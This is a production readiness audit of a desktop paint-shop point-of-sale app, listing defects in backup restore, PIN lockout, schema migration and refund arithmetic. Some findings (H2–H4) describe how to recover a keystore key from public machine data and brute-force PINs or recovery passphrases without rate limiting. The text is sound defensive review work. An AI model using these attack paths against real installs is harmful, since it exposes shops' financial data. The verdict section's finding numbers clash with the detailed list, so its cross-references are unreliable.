# PaintKiDukaan — Production Readiness Audit

**Version audited:** 0.3.3 (`master`, clean tree)  
**Date:** 2026-09-22  
**Findings:** 171 survived adversarial verification (8 critical, 48 high, 69 medium, 46 low); 41 raised findings were refuted and dropped.

Method: 24 independent persona auditors swept the codebase, each restricted to findings verified by reading source and citing `path:line`. Every finding was then re-derived by a skeptic agent instructed to refute it (default verdict: refuted), and every critical/high additionally by an impact agent that judged real-world harm for a single-shop, local-desktop, offline deployment and corrected inflated severity. A finding is listed here only if no verifier refuted it and at least one confirmed it.

---

## Verdict

**Not production ready.** The architecture is sound and the engineering discipline is real — RBAC is codegen-enforced from a single manifest, money is integer paise end to end, stock is a trigger-driven ledger, and there is a genuine regression suite. The blockers are not structural. They are a small number of specific, fixable defects concentrated in three places: **disaster recovery, the upgrade path, and refund/ledger arithmetic.**

The single most serious issue is not any one bug but a **compounding failure chain**:

1. Three mistyped PINs permanently disable the owner's real PIN (C3/C4). Not an attack — ordinary mistyping. The shop is locked out of its own database.
2. The obvious remedy is to restore from backup — but a passphrase-keyed backup can never be opened, because the UI collects the passphrase and the IPC layer silently drops it (C5/C7).
3. The other remedy is to restore onto a fresh install — but that screen calls an owner-gated command at a moment when no session can exist, so it always denies (C8).

Each of these is individually fixable in well under a day. Together they mean a shop that mistypes a PIN three times has **no recovery path at all**. Fix these four first; nothing else on this list matters by comparison.

A second cluster is upgrade safety: **C2** hard-bricks `Db::open` for any shop that installed between 2026-07-01 and 2026-07-24, on every launch thereafter, with no way back. If any such installs exist in the field, this is a data-stranding event.

The third cluster is money correctness — refunds exceeding what the customer paid (C1), ledgers that disagree with the outstanding shown beside them (H1), day-close cash that ignores credit settlements (H3). These do not lose data, but they produce wrong rupee figures shown to customers.

---

## Baseline health (measured directly, not agent-reported)

| Check | Result |
|---|---|
| `pnpm typecheck` | **Pass** — clean |
| `pnpm build` | **Pass** — 12.88 s; route-level code-splitting working |
| `cargo test` (real suites) | **Pass** — 178 passed, 0 failed, 2 ignored |
| `pnpm test` | **Flaky** — 378/378 pass idle; 4 tests in 3 files fail under CPU load |
| `pnpm lint` | **Fail** — 232 errors (223 `no-unused-vars`, 7 banned `invalidateQueries`, 1 `no-redeclare`, 1 intentional `no-control-regex`) |
| `pnpm audit` | 16 advisories (6 high) — **but only `dompurify` (low) actually ships** |
| `cargo test --test poc_security` | 7/10 "fail" — **by design**, inverted-polarity suite; no open vulnerabilities |

Notes on the baseline, each verified rather than assumed:

- **The flaky tests sit on a blocking CI gate.** `pnpm test` has no `continue-on-error` in `.github/workflows/ci.yml`. `InvoiceSearchInput.test.tsx:78` (a `waitFor` race) and `ShopSettings.test.tsx:29` (a 5 s timeout) failed when the machine was loaded and passed when idle. This will produce intermittently red CI that trains the team to re-run rather than investigate.
- **The `audit` CI job is `continue-on-error: true` at job level**, so `pnpm audit` and `cargo audit` advisories can never block a release. Today that is harmless — every current high advisory is build tooling (browserslist, postcss, nanoid, undici) that never reaches a user, and `pnpm audit --prod` is only noisy because `boneyard-js@1.9.0` wrongly declares `vite` as a runtime dependency. But the gate would equally not stop a real one.
- **`poc_security` is not a broken suite.** It is deliberately inverted (a *pass* means the vulnerability still reproduces). The three passing tests are the two already-inverted `_rejects_`/`_denies_` cases plus one documenting an intentional design decision, so **no POC vulnerability is currently open**. CI marks it non-gating with an accurate explanatory comment. The one real cleanup is that the other seven fixes landed without inverting their tests, leaving `cargo test` red by default.
- **`minisign.key` is committed to git** (commit `c443dad`), but `git log -S` against `tauri.conf.json` confirms its public half (`CB9DEF1F2B283EB2`) was **never** the active updater key (`FBD4225D4ED090D3`). It is an encrypted secret key for a keypair that never signed a release. Purge and rotate as hygiene — this is not "attackers can sign updates".
- **The `xlsx` → `@e965/xlsx` CVE override is working** (`node_modules/xlsx` resolves to `@e965/xlsx@0.20.3`). The pnpm-11 warning on every command is only about the deprecated `package.json` `pnpm.overrides` location; the live override is in `pnpm-workspace.yaml`. Delete the dead `package.json` copy to silence the noise.
- **The CI comment on the lint gate is stale**: it says "10 raw .invalidateQueries() calls as of 0.3.3"; the actual count is 7.
- **`PrimitiveShowcase` ships in the production bundle** (10.7 kB). The `#/__showcase` route is gated on `import.meta.env.DEV`, but `React.lazy`'s dynamic import still emits the chunk.

---

## Suggested order of work

1. **Recovery chain — C3/C4, C5/C7, C8.** A shop cannot be left with no way back into its own data.
2. **C2 upgrade brick.** Determine whether any field installs fall in the 2026-07-01..2026-07-24 window before shipping another migration.
3. **C1, C6** — refund over-payment and Inward double-submit. Both are small, bounded diffs.
4. **The money highs** — H1, H3, H5, H2 — wrong rupee figures shown to customers.
5. **De-flake `pnpm test`**, then make `pnpm lint` and the `audit` job blocking once their existing backlogs are cleared. A gate that never fails is not a gate.
6. The medium and low tiers as ordinary backlog.

---

## Findings by dimension

| Dimension | Critical | High | Medium | Low | Total |
|---|--:|--:|--:|--:|--:|
| backup | 2 | 1 | 3 |  | 6 |
| money | 1 | 6 | 2 |  | 9 |
| ux | 1 | 4 | 3 |  | 8 |
| crypto | 1 | 3 |  | 2 | 6 |
| schema | 1 | 2 | 2 | 2 | 7 |
| pde | 1 | 1 | 2 | 1 | 5 |
| ipc | 1 | 1 | 1 | 1 | 4 |
| import |  | 6 | 3 | 1 | 10 |
| stock |  | 4 | 3 | 1 | 8 |
| txn |  | 4 | 1 |  | 5 |
| panics |  | 4 |  | 1 | 5 |
| time |  | 3 | 3 | 2 | 8 |
| perf |  | 2 | 6 | 1 | 9 |
| react |  | 2 | 4 | 1 | 7 |
| print |  | 1 | 5 | 3 | 9 |
| sql |  | 1 | 4 | 2 | 7 |
| tests |  | 1 | 4 | 2 | 7 |
| state |  | 1 | 3 | 6 | 10 |
| supply |  | 1 | 2 | 2 | 5 |
| a11y |  |  | 6 | 4 | 10 |
| rbac |  |  | 4 | 2 | 6 |
| arch |  |  | 3 | 4 | 7 |
| errors |  |  | 3 | 4 | 7 |
| routing |  |  | 2 | 4 | 6 |

---

## Critical (8)

### C1. The recovery passphrase the user types is silently discarded on every restore path — a passphrase-keyed backup can never be opened

- **Where:** `src/shell/lib/ipc.ts:208`
- **Dimension:** backup
- **Corroborated:** DUP-RESTORE — ipc + backup independently found the same dropped-passphrase defect

**Failure scenario**

> `backup_now` forwards `passphrase` to the backend (src-tauri/src/commands/backup.rs:347-351, `passphrase: Option<String>`), so an envelope gets keyed with whatever the owner typed in BackupPanel. `restore`, `test_restore` and `restore_into_first_launch` take NO passphrase parameter at all (src-tauri/src/commands/backup.rs:372-376, 447-451, 406-410) — the `passphrase` argument is accepted by the TS wrapper and thrown away. The only keys a restore ever tries are `restore_key_candidates` (src-tauri/src/commands/backup.rs:308-323): the in-memory `state.recovery_passphrase` and the live DEK hex. Concretely: owner opens Settings → Backup, types their written-down recovery phrase "paint-shop-2026-key", clicks "Back up now". Envelope is keyed with that phrase. App restarts (`recovery_passphrase` resets to None — src-tauri/src/commands/auth/types.rs:194). Owner opens RestoreDialog, picks the envelope, types the exact same correct phrase, clicks "Test recover". Backend tries only the DEK hex, AES-GCM tag fails, user gets "decryption failed". There is no code path anywhere in the app that can open that envelope. Every backup the shop believes it made with its recovery phrase is permanently unreadable.

**Evidence**

```
  backupNow: (passphrase: string) =>
    invoke<BackupMetadata>("backup_now", { passphrase }),
  restore: (path: string, passphrase: string) =>
    invoke<void>("restore", { path }),
  testRestore: (path: string, passphrase: string) =>
    invoke<TestRestoreResult>("test_restore", { path }),
  backupStatus: () => invoke<BackupStatus>("backup_status"),
  restoreIntoFirstLaunch: (envelopePath: string, passphrase: string) =>
    invoke<void>("restore_into_first_launch", { path: envelopePath }),
```

**Suggested fix**

Add `passphrase: Option<String>` to `restore`, `test_restore` and `restore_into_first_launch`, push it to the front of `restore_key_candidates`, and pass it from ipc.ts (`invoke("restore", { path, passphrase })`). Until then `backup_now` must reject a caller-supplied passphrase rather than write an envelope nothing can open.


### C2. First-launch restore is unreachable: `restore_into_first_launch` requires an owner session, but the first-launch screen has none

- **Where:** `commands.toml:38`
- **Dimension:** backup

**Failure scenario**

> `authorize` (src-tauri/src/security/ipc_auth.rs:937-992) short-circuits only for `Role::Public`; for anything else it reads `state.session` and returns `Unauthorized("command '{cmd_name}' denied: no session")` when it is `None`. The ONLY caller of this command is src/lib/security/firstLaunchRestore.tsx:106, which is rendered when `appBootstrap()` returns `kind === "first_launch"` — i.e. no DB, no users, no session has ever been created. Concretely: shop's PC dies, owner installs the app on a replacement machine, carries the `.pkb1` file over, reaches the "Restore from backup" screen, picks the file, enters the passphrase, clicks restore → `command 'restore_into_first_launch' denied`. There is no other way to get a backup onto a fresh install (`restore` is also owner-gated and needs an unlocked DB). The disaster the whole backup subsystem exists for is exactly the one it cannot serve.

**Evidence**

```
restore_into_first_launch = "owner"
```

**Suggested fix**

Mark `restore_into_first_launch` as `public` in commands.toml (like the sibling `first_launch_setup` and `restore_from_recovery`) and have the command itself refuse to run when a DB/keystore already exists, so the bootstrap-only window is enforced by state rather than by a role that cannot exist yet.


### C3. Three wrong PIN entries permanently disable the owner's real PIN; nothing ever clears the deception flag

- **Where:** `src-tauri/src/commands/auth/commands.rs:228`
- **Dimension:** crypto
- **Corroborated:** DUP-PIN — crypto + pde independently found the same PIN lockout defect

**Failure scenario**

> `DECEPTION_THRESHOLD = 3` (lockout.rs:34) but `DEFAULT_MAX_FAILED_ATTEMPTS = 5` (lockout.rs:27). Owner mistypes the PIN three times. Attempt 3 persists `deception_mode = 1` into the sidecar; no lockout fires, so `locked_until` stays `None`. Every later `unlock` now returns at the `read_deception_flag` branch into `unlock_into_decoy`, which only tries the Decoy and Duress rows and ends in `Err(AppError::WrongPin)` (lockout.rs:428) — the correct real PIN is never tested again, and the failure counter is never incremented either, so the lockout that would have expired and called `clear_lockout` (the only path that clears the flag besides `lock()`, which needs a live session) can never fire. On a standard install with no PDE provisioned there is no decoy row at all, so the owner's books are unreachable by PIN forever after three typos; the only remaining door is `restore_from_recovery`, and a shop owner who filed the passphrase away badly has lost the ledger. Even a PDE install is affected: the real PIN is dead and only decoy/duress PINs open anything.

**Evidence**

```
// unlock(), failure path:
            record_failed_attempt(&db_path, attempts)?;

            if attempts == DECEPTION_THRESHOLD {
                set_deception_flag(&db_path, true)?;
            }

            if attempts >= max_failed_attempts(&state) {
                handle_lockout(&state, attempts)?;
            }
// unlock(), entry path:
    if read_deception_flag(&db_path)? {
        return unlock_into_decoy(&state, &db_path, &pin);
    }
```

**Suggested fix**

Set the deception flag only when a decoy row actually exists, and always evaluate the real keywrap row first: run `pin_entry::try_unlock` and route to the decoy only when the PIN did not match the real row. A correct real PIN must clear `deception_mode` and the failure counter.


### C4. Restore commands accept no passphrase — the UI collects one and the IPC wrapper silently drops it, making passphrase-keyed backups permanently unrestorable

- **Where:** `src/shell/lib/ipc.ts:208`
- **Dimension:** ipc
- **Corroborated:** DUP-RESTORE — ipc + backup independently found the same dropped-passphrase defect

**Failure scenario**

> Owner opens Settings → Backup, types recovery passphrase "monsoon-ledger-42", clicks Backup Now. `do_backup` takes the override and Argon2id-keys the .pkb1 envelope on that string. The machine is rebuilt (or the app simply restarts): `state.recovery_passphrase` is only ever written at recovery.rs:190 inside `first_launch_setup`, never repopulated by `unlock`, so after any restart it is None. Owner opens Restore, browses to the envelope, types the same correct passphrase. `src/shell/lib/ipc.ts:208` accepts the `passphrase` argument and never puts it in the invoke args; the Rust command has no such parameter to receive it. `restore_key_candidates` therefore yields only the DEK hex, `decrypt_and_verify` fails AES-GCM authentication, and the user sees a generic failure. On a fresh install taking the "Restore from backup" branch (firstLaunchRestore.tsx:106), both `recovery_passphrase` and `db` are None, so `keys` is empty, the loop body never executes, and `with_restore_keys` returns `"restore failed: no recovery passphrase on file"`. Net effect: every backup created with a typed passphrase is unrecoverable, and disaster recovery onto a new machine — the entire purpose of the backup feature — cannot succeed under any input.

**Evidence**

```
// src/shell/lib/ipc.ts:206-214
  backupNow: (passphrase: string) =>
    invoke<BackupMetadata>("backup_now", { passphrase }),
  restore: (path: string, passphrase: string) =>
    invoke<void>("restore", { path }),
  testRestore: (path: string, passphrase: string) =>
    invoke<TestRestoreResult>("test_restore", { path }),
  backupStatus: () => invoke<BackupStatus>("backup_status"),
  restoreIntoFirstLaunch: (envelopePath: string, passphrase: string) =>
    invoke<void>("restore_into_first_launch", { path: envelopePath }),

// src-tauri/src/commands/backup.rs:369-375 — no passphrase param at all
pub fn restore<R: tauri::Runtime>(
    state: State<'_, AppState>,
```

**Suggested fix**

Add `passphrase: Option<String>` to `restore`, `test_restore` and `restore_into_first_launch` (mirroring `backup_now`), pass it through in the three `src/shell/lib/ipc.ts` wrappers, and have `restore_key_candidates` push the caller-supplied passphrase as the first candidate ahead of the in-memory one and the DEK.


### C5. Refund-cap check ignores sale_items.line_discount, so a discounted line can be refunded for more than the customer paid

- **Where:** `src-tauri/src/commands/sales/return_sale.rs:221`
- **Dimension:** money

**Failure scenario**

> `price` comes from `SELECT sale_id, qty, price FROM sale_items` — the GROSS unit price. `sale_items.line_discount` (a whole-line rupee amount: `line_value = round(qty*price) - line_discount`, helpers.rs:177-180) is never read, and the frontend computes the return subtotal with the discount hardcoded to zero (`computeLineValue(line.qty, line.price, 0)`, ReturnPage.tsx:169). Bill INV/0007, two lines: line A = 10 pcs @ 10000 paise with line_discount 50000 (gross ₹1000, net ₹500); line B = 1 pc @ 200000 (₹2000). subtotal 250000, total 250000, paid 250000 cash. Customer returns all 10 of line A. Frontend sends qty 10, refund_paise 10000 → refund_total = 100000 (₹1000). Every guard passes: 10000 > 10000 is false; refund_total 100000 <= sale_total 250000 (line 290); cash_share 100000 <= paid_amount 250000 (line 280). The shop hands back ₹1000 in cash for goods it sold for ₹500 and the drawer is ₹500 short, with the sale row left at total 150000 / paid 150000 so nothing downstream flags it.

**Evidence**

```
            if l.refund_paise > price {
                return Err(ReturnError::RefundExceedsPrice {
                    line: i,
                    refund: l.refund_paise,
                    price,
                });
            }
```

**Suggested fix**

Cap the refund at the net unit price actually charged: select `line_discount` alongside `qty, price` and compare against `((qty*price).round() - line_discount) / qty` (i.e. reject when `(l.qty * l.refund_paise as f64).round() as i64 > net_line_value * l.qty / sold_qty`). Comparing the per-line refund against the line's net value is the simpler form and also covers the multi-unit case.


### C6. Deception mode is a one-way door: three wrong PINs permanently reject the owner's real PIN, on every install, PDE or not

- **Where:** `src-tauri/src/commands/auth/commands.rs:150`
- **Dimension:** pde
- **Corroborated:** DUP-PIN — crypto + pde independently found the same PIN lockout defect

**Failure scenario**

> A staff member or the owner mistypes the PIN three times at the lock screen. On attempt 3 set_deception_flag(true) fires; handle_lockout does not, because DECEPTION_THRESHOLD (3) < DEFAULT_MAX_FAILED_ATTEMPTS (5), so locked_until stays NULL (default_lockout_row, keystore.rs:188-198). On attempt 4 the deception branch at commands.rs:150 returns before the Err arm, so failed_attempts never increments again, handle_lockout never runs, locked_until is never written, and current_lockout_until keeps returning None — the clear_lockout at commands.rs:147 can never fire. unlock_into_decoy only tries the Decoy and Duress keywrap rows (lockout.rs:303, 358) and otherwise returns WrongPin, so the correct real PIN is rejected forever, across restarts, because the flag lives in the sidecar. On an install that never enabled PDE there are no decoy/duress rows at all, so every PIN — including the right one — returns WrongPin: total, permanent loss of access to the shop's ledger after three typos. The only escapes are restore_from_recovery (which does not clear the flag either, so the owner must remember to click Lock in that same session — commands.rs `lock` at line ~248 is the only other clear, and it requires an active session) or wipe_and_reset, which destroys the database. The `reset_deception` command the doc comment points at does not exist anywhere in the tree.

**Evidence**

```
// commands.rs:140-151
    if let Some(locked_until_unix) = current_lockout_until(&db_path)? {
        let now = now_unix();
        if now < locked_until_unix { return Err(AppError::LockedOut { ... }); }
        clear_lockout(&db_path, &state)?;   // the ONLY pre-session clear of the flag
    }

    if read_deception_flag(&db_path)? {
        return unlock_into_decoy(&state, &db_path, &pin);   // returns BEFORE the Err arm below
    }

// commands.rs:219-236 — the counter/lockout code the early return skips
        Err(e) => {
            let attempts = { ... *failed += 1; *failed };
```

**Suggested fix**

Clear the deception flag on any successful unwrap, not only via clear_lockout on a path that can no longer be reached: have unlock_into_decoy also attempt PinRole::Real and, on a match, call clear_lockout and fall through to the normal unlock, or gate the deception branch behind an active lockout window so it expires with the lockout. Either way, also clear the flag in restore_from_recovery.


### C7. M-INLINE-027 rebuilds day_close with `SELECT *` into a 16-column table after M-INLINE-021 already added 2 columns — Db::open hard-fails on installs from 2026-07-01..2026-07-24

- **Where:** `src-tauri/src/db/mod.rs:1045`
- **Dimension:** schema

**Failure scenario**

> Guard is `day_close_shop_uniq` missing (mod.rs:1016-1024). That index entered schema_final.sql in bc76075 (2026-07-24); the cash_in/cash_out ALTERs entered mod.rs in b2cdd94 (2026-07-01). Any shop that installed in that window has a `_schema_final_applied` marker DB whose day_close has 18 columns and no `day_close_shop_uniq`. On the next upgrade, `run_inline_migrations` reaches M-INLINE-027, the guard is true, and `INSERT INTO day_close_new SELECT * FROM day_close` aborts with `table day_close_new has 16 columns but 18 values were supplied`. The `?` propagates out of `Db::open` (mod.rs:79), so the app never opens the database again — on every subsequent launch too, since nothing was committed. Reproduced against sqlite3 with the same shape: `Error: in prepare, table day_close_new has 17 columns but 19 values were supplied`. `db_migration_roundtrip.rs` does not cover this: it only ages the fixture backwards on M-INLINE-039/040 (lines 44-64), never on the day_close index.

**Evidence**

```
M-INLINE-021 (mod.rs:806-822) runs FIRST and widens day_close:
                conn.execute_batch(
                    "ALTER TABLE day_close ADD COLUMN cash_in_paise INTEGER NOT NULL DEFAULT 0;",
                )?;
... ADD COLUMN cash_out_paise INTEGER NOT NULL DEFAULT 0;

M-INLINE-027 (mod.rs:1026-1047) then rebuilds it with a 16-column DDL that omits both, and copies positionally:
                    "CREATE TABLE day_close_new (
                       id ... updated_by         INTEGER REFERENCES users(id) ON DELETE NO ACTION
                     );
                     INSERT INTO day_close_new SELECT * FROM day_close;
                     DROP TABLE IF EXISTS day_close;
                     ALTER TABLE day_close_new RENAME TO day_close;
```

**Suggested fix**

Name the columns on both sides — `INSERT INTO day_close_new (id, day, …, updated_by) SELECT id, day, …, updated_by FROM day_close` — and add `cash_in_paise`/`cash_out_paise` to the day_close_new DDL so the rebuild does not silently drop them.


### C8. Inward save has no in-flight guard — a second click or F9 receives the whole delivery twice

- **Where:** `src/pos/purchases/InwardPage.tsx:471`
- **Dimension:** ux
- **Corroborated:** DUP-INWARD — ux + react found the same double-submit

**Failure scenario**

> Stocker keys in a 40-line delivery and presses F9. `createInward` writes the purchase row, 40 `purchase_items`, and 40 `stock_movements` rows through SQLCipher; the trigger-driven `stock_balances` update makes this take a visible beat. The Save button stays fully enabled and un-spinning (no `loading` prop), and the only visual feedback is a toast that has not rendered yet. Seeing nothing happen, the stocker presses F9 again. The second `submit()` reads the still-populated `lines` closure and fires a second `createInward` — a second purchase number, a second set of 40 receipt movements. Stock for every line is now double what physically arrived, and the vendor outstanding is double-billed. `purchase_number` is UNIQUE (schema.sql:435) but is minted fresh per call, so it catches nothing.

**Evidence**

```
        {/* Save */}
        <Button
          type="button"
          onClick={() => void submit()}
          disabled={lines.length === 0}
          shortcut="F9"

// submit() itself has no re-entrancy check (InwardPage.tsx:173-181):
  async function submit(): Promise<PurchaseCreated | null> {
    const inwardLines = toInwardLines(lines);
    if (inwardLines.length === 0) {
      toast.warning("Pick at least one item before saving");
      return null;
    }
```

**Suggested fix**

Add a `const [submitting, setSubmitting] = useState(false)` guard at the top of `submit()` (`if (submitting) return null;`), set it in a try/finally, and pass `loading={submitting}` plus `disabled={lines.length === 0 || submitting}` to both the Save and "Save & batch print" buttons — matching what ReturnPage and SalesPage already do.


---

## High (48)

### H1. A second restore deletes the only copy of the pre-restore database

- **Where:** `src-tauri/src/backup.rs:426`
- **Dimension:** backup

**Failure scenario**

> `.prev` is the app's only rollback copy — the RestoreDialog promises it in so many words ("The previous data is saved separately", src/shell/backup/RestoreDialog.tsx:175). It is a single fixed path, and every restore unlinks whatever is there first. Concretely: owner restores yesterday's envelope, sees it is the wrong day, and immediately restores the correct one. On the second run `prev_path.exists()` is true (it holds the shop's actual live database from before the first restore), so it is deleted, and `.prev` is then filled with the wrong-day database that the first restore installed. The real pre-restore data — everything since the last backup — is gone with no warning, while the dialog still says the previous data was saved.

**Evidence**

```
    // ponytail: remove stale .prev if present — rename fails if dest exists
    if prev_path.exists() {
        log::warn!("removing stale .prev: {}", prev_path.display());
        fs::remove_file(&prev_path)?;
    }
    fs::rename(live_db, &prev_path)?;
```

**Suggested fix**

Name the rollback copy uniquely (`<live_db>.<unix_ms>.prev`) and keep the last N, or refuse to overwrite an existing `.prev` and make the owner acknowledge discarding it.


### H2. macOS/Linux keystore envelope key is derived from public machine data, so the sidecar seal stops nobody who has the machine

- **Where:** `src-tauri/src/security/dpapi_keystore.rs:281`
- **Dimension:** crypto
- **Severity:** high *(raised as critical, corrected by impact review)*

**Failure scenario**

> `tauri.conf.json:42` ships `"targets": ["nsis", "dmg", "app"]`, so macOS is a release platform. On macOS the AES-256 key that seals `<db>.keystore` is `SHA-256("paintkiduakan-master.keystore.v1" || kern.uuid || keystore_path)`. All three inputs are public: the constant is in the binary, `kern.uuid` is readable by any unprivileged process (`sysctl -n kern.uuid`) and is stamped on the seized machine, and the path is fixed by the app. The Keychain entry is only a cache of that same derived value (`get_or_create_key` derives it on first run and stores it), and `dpapi_decrypt` falls back to the derivation whenever the Keychain read fails — so an attacker never needs the Keychain or the user's login password. Seize the laptop, compute the key, decrypt the sidecar, and you hold `pin_salt`, `pin_params` and `pin_wrapped_dek` in the clear. From there the 6-digit PIN is a 10^6 offline Argon2id search (64 MiB / t=3, `crypto/kdf.rs:27`) with the app-level lockout, deception trap and duress wipe all bypassed — precisely the attack this module's own header says it exists to prevent ("an attacker who stole the disk image could read pin_salt / pin_params / pin_verifier / pin_wrapped_dek in the clear and run offline Argon2id brute-force"). The Windows DPAPI branch does bind to the user's login secret; the macOS/Linux branch is obfuscation, not encryption.

**Evidence**

```
fn derive_key(db_id: &str) -> [u8; 32] {
    let machine_id = read_machine_id();
    let mut hasher = Sha256::new();
    hasher.update(crate::obs!("paintkiduakan-master.keystore.v1").as_bytes());
    hasher.update(machine_id.as_bytes());
    hasher.update(db_id.as_bytes());
...
// get_or_create_key(), same file:
    let key = derive_key(db_id);
    let encoded = base64::engine::general_purpose::STANDARD.encode(key);
    let _ = entry.set_password(&encoded);
    Ok(key)
// dpapi_decrypt(), same file:
    // Keyring entry drifted (e.g. macOS Keychain cleared); fall back to the
```

**Suggested fix**

Make the envelope key a real secret on non-Windows: generate 32 random bytes on first use, store only those in the Keychain/secret-service (`Entry::set_password`), and return a hard error when the entry is missing instead of falling back to `derive_key`. Losing the Keychain entry must force a recovery-passphrase restore, not silently reopen the sidecar.


### H3. restore_from_recovery has no lockout, no attempt counter, and rewrites the PIN — it is a rate-limit-free bypass of every PIN defence

- **Where:** `src-tauri/src/commands/recovery.rs:296`
- **Dimension:** crypto

**Failure scenario**

> `unlock` (commands.rs:140-152) checks `current_lockout_until`, records every failure via `record_failed_attempt`, and trips deception mode. `login_user` and `verify_owner_pin` mirror that policy — the comments call it "CWE custom #9". `restore_from_recovery` is `public` in commands.toml, is reachable from the locked screen, and does none of it: no `current_lockout_until`, no `record_failed_attempt`, no `handle_lockout`, no deception check. An attacker at a locked machine can issue unlimited `restore_from_recovery` IPC calls guessing the passphrase; the only cost is one 256 MiB Argon2id per try, and the 5-attempt lockout, the exponential backoff and the deception trap never engage. The passphrase floor is 12 characters of anything (`recovery.rs:70`, `:257` — `passphrase.len() < 12`), with no composition or blocklist check, so "aaaaaaaaaaaa" or "shopname2019" is accepted; against a guessable 12-char phrase this is a strictly weaker door than the rate-limited PIN. Worse, a successful guess silently calls `rewrap_pin` and persists a new PIN, so the legitimate owner's PIN stops working and the intrusion looks like their own forgetfulness.

**Evidence**

```
pub fn restore_from_recovery(
    state: State<AppState>,
    app: AppHandle,
    passphrase: String,
    new_pin: String,
) -> Result<Session, AppError> {
    validate_owner_pin(&new_pin)?;
...
    // Read keywrap, unwrap with recovery.
    let mut row = read_keywrap_from_keystore(&db_path)?;
    let dek = keywrap::unwrap_with_recovery(&row, &passphrase)?;

    // Rewrap with the new PIN.
    keywrap::rewrap_pin(&mut row, &dek, &new_pin)?;
```

**Suggested fix**

Run the same lockout gate as `unlock` around the recovery attempt: check `current_lockout_until`, call `record_failed_attempt`/`handle_lockout` on `WrongRecoveryPassphrase`, and clear on success. Do not rewrap the PIN until the passphrase has verified.


### H4. The decrypted keystore is written to the OS temp directory on every unlock attempt and survives any hard kill

- **Where:** `src-tauri/src/commands/auth/keystore.rs:121`
- **Dimension:** crypto
- **Severity:** high *(raised as medium, corrected by impact review)*
- **Note:** only one verifier completed for this finding (a verifier agent crashed); confirmed by reproduction, not re-checked for impact.

**Failure scenario**

> Every keystore touch — `unlock`, each failed-attempt record, each lockout read, `read_deception_flag`, `try_unlock` — calls `open_keystore`, which writes the fully decrypted sidecar (pin_salt, pin_params, pin_wrapped_dek, pin_verifier, rec_wrapped_dek for all three PDE rows) as a plain file under `TMPDIR`/`%TEMP%`. Cleanup lives entirely in `KeystoreConn::drop` and `TempDir::drop` (keystore.rs:93-106). Drop does not run when the process is killed: a `taskkill /F`, an OOM kill, a panic-abort, a power cut, or the machine simply being seized while the app is open leaves that plaintext file in the temp directory indefinitely. An attacker who finds it skips the envelope entirely and has the offline Argon2id brute-force target the sidecar encryption exists to withhold. The window is also not small — it is re-opened on literally every wrong PIN entry.

**Evidence**

```
pub(crate) fn open_keystore(path: &Path) -> Result<KeystoreConn, AppError> {
    let temp_dir = tempfile::TempDir::new()?;
    lock_dir_perms(temp_dir.path())?;
    let keystore_path = temp_dir.path().join("keystore.sqlite");

    if path.exists() {
        let raw = std::fs::read(path)?;
...
        let plaintext = dpapi_keystore::decrypt_keystore(&raw, &path.to_string_lossy())?;
        std::fs::write(&keystore_path, &plaintext)?;
    }
```

**Suggested fix**

Keep the decrypted sidecar off the filesystem: open it with `Connection::open_in_memory()` and load/serialize via `rusqlite`'s serialize/deserialize (or `VACUUM INTO` a memory DB) instead of `std::fs::write` to a tempfile. Failing that, sweep stale `keystore.sqlite` tempfiles on startup before the first open.


### H5. A purchase date the importer cannot parse silently becomes today — the whole historical import lands on the import date

- **Where:** `src-tauri/src/commands/import.rs:836`
- **Dimension:** import

**Failure scenario**

> date_to_ms (src-tauri/src/commands/sales/helpers.rs:367-374) accepts only `%Y-%m-%d` and ends with `.unwrap_or_else(now_epoch_ms)` — any other format is swallowed and replaced with the current timestamp, with no ImportRowError and no skip. Excel in an Indian locale writes dates as `15-01-2025` or `15/01/2025`; a customer's vendor-bill sheet almost always carries one of those. Import 8000 purchase rows spanning April 2024 to March 2025: every single `bill_date` is written as the moment of import. The result screen reports "8000 created, 0 skipped" — a clean success. Vendor aging, purchase-history reports, and any date-ranged cost analysis now show a year of purchases stacked on one day, and there is no record of the original dates to recover from. The frontend cannot catch it either: the `type: "date"` declaration on src/pos/purchases/CsvImportDialog.tsx:10 is dead for the reason in the SpreadsheetImportDialog finding above, and even if it were live, `new Date("05/03/2025")` is a *valid* JS date (May 3, US order) for what the sheet means as 5 March.

**Evidence**

```
let date_str = get_field(row, &hmap, &["date", "bill_date"])
    .unwrap_or_else(|| chrono::Local::now().format("%Y-%m-%d").to_string());
let bill_date = date_to_ms(&date_str);
```

**Suggested fix**

Parse the date cell explicitly against a small list of formats (%Y-%m-%d, %d-%m-%Y, %d/%m/%Y) and push an ImportRowError + skip when none match, instead of falling back to `now`.


### H6. A `location` column holding a location NAME is silently discarded in the inward import and the stock is posted to the default location

- **Where:** `src-tauri/src/commands/import.rs:841`
- **Dimension:** import

**Failure scenario**

> `parse::<i64>()` on "Godown" returns Err, `.ok()` turns it into None, and `unwrap_or` quietly substitutes the default location. The location_id then goes straight into the `purchases` row (line 879) and into insert_stock_movement (line 909-919), so the stock physically lands somewhere it was never received. Concretely: a shop with two locations imports an 8000-line vendor-bill sheet whose `Location` column reads "Godown" for 3000 rows and "Shop Floor" for 5000. All 8000 rows post to whichever location `ORDER BY is_default DESC, id LIMIT 1` returns (line 708), and the import reports "8000 created, 0 skipped". Per-location stock is now wrong in both directions with no error trail, and it is only discovered at the next physical count. The same file already knows how to do this correctly for the items import — resolve_primary_location (import.rs:551-566) looks the name up and returns `AppError::Validation("primary location '{n}' does not exist")` — so the two importers disagree on the meaning of the same column name.

**Evidence**

```
// Location
let location_id = get_field(row, &hmap, &["location", "location_id"])
    .and_then(|s| s.parse::<i64>().ok())
    .unwrap_or(default_location_id);
```

**Suggested fix**

Reuse resolve_primary_location for the inward path's `location` cell (try i64 first, then name lookup) and push a per-row error when the name resolves to nothing, instead of `unwrap_or(default_location_id)`.


### H7. An unparseable cost cell in the inward import silently substitutes the item's master cost, so the purchase total is a number the sheet never contained

- **Where:** `src-tauri/src/commands/import.rs:780`
- **Dimension:** import

**Failure scenario**

> `parse_paise` (import.rs:139-169) returns None for anything its rupee-cleanup doesn't reduce to digits — "free", "N/A", "-", "TBD", "1.2.3" all fail. `unwrap_or(item.cost_paise)` then uses the item master's current cost as though the sheet had said so. Import a vendor bill where 200 of 8000 lines are free samples marked "free" in the cost column against an item whose master cost is ₹450: each of those lines writes `unit_price_paise = 45000` and `line_total_paise = qty * 45000` into purchase_items (line 894-897) and the same figure into `purchases.total_paise` (line 876-879). The vendor payable is inflated by ₹450 × qty × 200 lines, the run reports "8000 created, 0 skipped", and nothing in ImportResult.errors hints that a cost was substituted. The items importer treats the identical parse failure as fatal for the row — import.rs:303-313 pushes `unparseable cost_price: "{s}"` and skips — so the two importers disagree about whether a garbage money cell is an error.

**Evidence**

```
